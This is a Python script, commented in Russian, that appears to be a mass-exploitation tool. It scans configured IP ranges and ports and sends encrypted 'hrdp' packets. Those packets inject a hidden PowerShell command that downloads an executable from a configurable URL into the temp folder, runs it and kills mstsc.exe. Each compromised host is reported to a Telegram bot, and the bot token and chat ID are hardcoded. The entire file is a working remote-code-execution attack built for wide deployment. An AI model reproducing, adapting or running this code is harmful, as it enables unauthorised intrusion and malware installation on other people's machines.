import socket
import io
import time
import random
import string
import hashlib
import os
from Cryptodome.Cipher import AES
from Cryptodome.Util.Padding import pad, unpad
from colorama import Fore, init
import platform
import argparse
import ipaddress
import threading
from concurrent.futures import ThreadPoolExecutor
import json
import requests
import logging
from tqdm import tqdm
# В начале скрипта
import nmap  # pip install python-nmap

def fast_scan(ips, ports):
    nm = nmap.PortScanner()
    scan_results = nm.scan(hosts=','.join(ips), ports=','.join(map(str, ports)), arguments='-n -T4')
    open_hosts = []
    for host in nm.all_hosts():
        if nm[host].state() == 'up':
            for proto in nm[host].all_protocols():
                for port in nm[host][proto].keys():
                    if nm[host][proto][port]['state'] == 'open':
                        open_hosts.append((host, port))
    return open_hosts

init()  # Инициализация colorama
logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s')
start_time = time.time()
# ======================= отправка уведомления в тг бота =======================
TOKEN = "7327749131:AAF3-fsV1Owfu_RxG04w6pcukVq-yxvSCEw"
CHAT_ID = "1194992232"

def send_telegram_message(text):
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    params = {
        "chat_id": CHAT_ID,
        "text": text
    }
    response = requests.post(url, params=params)
    return response.json()

# Пример использования
send_telegram_message("скрипт запущен")

# ======================= КОНФИГУРАЦИЯ =======================
class Config:
    def __init__(self):
        self.config_file = 'config.json'
        self.ips_file = 'ips.txt'
        self.default_config = {
            "max_threads": 100,
            "timeout": 2,
            "key": "<123456789>",
            "ports": "80,443,8000-9000",
            "file_url": "http://example.com/payload.exe"
        }
        self.load_config()

    def load_config(self):
        if not os.path.exists(self.config_file):
            self.save_config()
        
        with open(self.config_file, 'r') as f:
            self.config = json.load(f)
        
        # Парсинг портов (поддержка диапазонов)
        self.config['ports'] = self.parse_ports(self.config.get('ports', '80,443'))
        
        if not os.path.exists(self.ips_file):
            with open(self.ips_file, 'w') as f:
                f.write("192.168.1.0/24\n10.0.0.1-10.0.0.100")

    def save_config(self):
        with open(self.config_file, 'w') as f:
            json.dump(self.default_config, f, indent=4)

    def parse_ports(self, ports_config):
        ports = []
        if isinstance(ports_config, list):
            return ports_config
        elif isinstance(ports_config, str):
            for part in ports_config.split(','):
                part = part.strip()
                if '-' in part:
                    start, end = map(int, part.split('-'))
                    ports.extend(range(start, end + 1))
                else:
                    ports.append(int(part))
        return ports

    def get_ips(self):
        ips = []
        with open(self.ips_file, 'r') as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                if '-' in line:  # Диапазон IP (10.0.0.1-10.0.0.100)
                    start_ip, end_ip = line.split('-')
                    start = ipaddress.IPv4Address(start_ip)
                    end = ipaddress.IPv4Address(end_ip)
                    while start <= end:
                        ips.append(str(start))
                        start += 1
                else:  # CIDR или одиночный IP
                    try:
                        network = ipaddress.ip_network(line, strict=False)
                        ips.extend([str(host) for host in network.hosts()])
                    except:
                        ips.append(line)
        return list(set(ips))  # Удаляем дубликаты

config = Config()

# ======================= ОСНОВНОЙ КОД =======================
class Packet:
    def __init__(self, *data: list[bytes]):
        self.data = data

    def write_bytes(self, into):
        into.write(b'<123456789>'.join(self.data))
    
    def get_bytes(self):
        b = io.BytesIO()
        self.write_bytes(b)
        return b.getbuffer().tobytes()

def genid(length=8):
    return ''.join(random.choice(string.ascii_uppercase + string.digits) for _ in range(length))

def sendpacket(sock, packet, key):
    key_hash = hashlib.md5(key.encode('utf-8')).digest()
    crypto = AES.new(key_hash, AES.MODE_ECB)
    data = packet.get_bytes()
    encrypted = crypto.encrypt(pad(data, 16))
    sock.send(str(len(encrypted)).encode('utf-8') + b'\0')
    sock.send(encrypted)
    return encrypted

def rce(host, port, key, file_url):
    client_id = genid()
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10)
        sock.connect((host, port))
        
        handshake_packet = Packet(b'hrdp', client_id.encode('utf-8'))
        sendpacket(sock, handshake_packet, key)
        time.sleep(0.5)
        
        file_extension = '.bat' if file_url.lower().endswith('.bat') else '.exe'
        random_filename = f"{genid(5)}{file_extension}"
        
        ps_command = (
            f"start powershell.exe -WindowStyle Hidden "
            f"$url = \\\"{file_url}\\\"; "
            f"taskkill /f /IM mstsc.exe; "
            f"$outputPath = \\\"$env:TEMP\\\\{random_filename}\\\"; "
            f"Invoke-WebRequest -Uri $url -OutFile $outputPath; "
            f"Start-Sleep -s 3; cmd.exe /c start \"\" $outputPath; "
            f"taskkill /f /IM mstsc.exe"
        )
        
        exploit_packet = Packet(
            b'hrdp+', 
            client_id.encode('utf-8'), 
            b" lol", 
            f"\" & {ps_command}".encode('utf-8'),
            b"1:1"
        )
        
        sendpacket(sock, exploit_packet, key)
        sock.close()
        return True
    except Exception as e:
        return False
    
def check_port(host, port, timeout=2):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            result = s.connect_ex((host, port))
            return result == 0
    except:
        return False

def scan_target(host, port, key, file_url, success_callback):
    try:
        if check_port(host, port, config.config['timeout']):
            print(Fore.YELLOW + f"[*] Проверяю {host}:{port}" + Fore.RESET)
            if rce(host, port, key, file_url):
                success_callback(host, port)
    except Exception as e:
        logging.error(f"Ошибка при сканировании {host}:{port} - {str(e)}")

def scan_network():
    found_event = threading.Event()
    ips = config.get_ips()
    ports = config.config['ports']
    key = config.config['key']
    file_url = config.config['file_url']
    max_threads = config.config['max_threads']
    vulnerable_hosts = []
    scanned = 0
    total_targets = len(ips) * len(ports)

    print(Fore.CYAN + "\n[*] Конфигурация сканирования:" + Fore.RESET)
    print(Fore.CYAN + f"[*] IP-адреса: {len(ips)} шт" + Fore.RESET)
    print(Fore.CYAN + f"[*] Порты: {len(ports)} шт" + Fore.RESET)
    print(Fore.CYAN + f"[*] Всего целей: {total_targets}" + Fore.RESET)
    print(Fore.CYAN + f"[*] Потоки: {max_threads}" + Fore.RESET)
    print(Fore.CYAN + f"[*] Таймаут: {config.config['timeout']} сек" + Fore.RESET)
    print(Fore.CYAN + f"[*] URL файла: {file_url}\n" + Fore.RESET)

    def handle_success(host, port):
        vulnerable_hosts.append(f"{host}:{port}")
        msg = f"[+] УСПЕШНО: {host}:{port}"
        print(Fore.GREEN + msg + Fore.RESET)
        send_telegram_message(msg)
        with open("vulnerable_hosts.txt", "a") as f:
            f.write(f"{host}:{port}\n")

    def update_progress():
        nonlocal scanned
        scanned += 1
        if scanned % 100 == 0:  # Выводим прогресс каждые 100 проверок
            print(Fore.BLUE + f"[*] Прогресс: {scanned}/{total_targets} ({scanned/total_targets:.1%})" + Fore.RESET)

    with tqdm(total=total_targets, desc="Сканирование") as pbar:
            with ThreadPoolExecutor(max_workers=max_threads) as executor:
                futures = []
                for ip in ips:
                    for port in ports:
                        futures.append(
                            executor.submit(
                                scan_target, 
                                ip, 
                                port, 
                                key, 
                                file_url,
                                handle_success
                            )
                        )
                
                for future in futures:
                    future.result()
                    pbar.update(1)

    # Финальный отчет
    report = (
        f"[Итог]\n"
        f"Проверено: {scanned} целей\n"
        f"Уязвимые хосты: {len(vulnerable_hosts)}\n"
        f"Время: {time.time() - start_time:.2f} сек"
    )
    
    print(Fore.CYAN + report + Fore.RESET)
    send_telegram_message(report)


def check_file_url(url):
    try:
        response = requests.head(url, timeout=10)
        return response.status_code == 200
    except:
        return False

if not check_file_url(config.config['file_url']):
    print(Fore.RED + "[!] Ошибка: файл по указанному URL недоступен!" + Fore.RESET)


def main():
    os.system("cls") if platform.system() == "Windows" else os.system("clear")
    print(Fore.YELLOW + "[*] Загрузка конфигурации..." + Fore.RESET)
    scan_network()

if __name__ == "__main__":
    # while True:
        
    #     time.sleep(1800)
        
    main()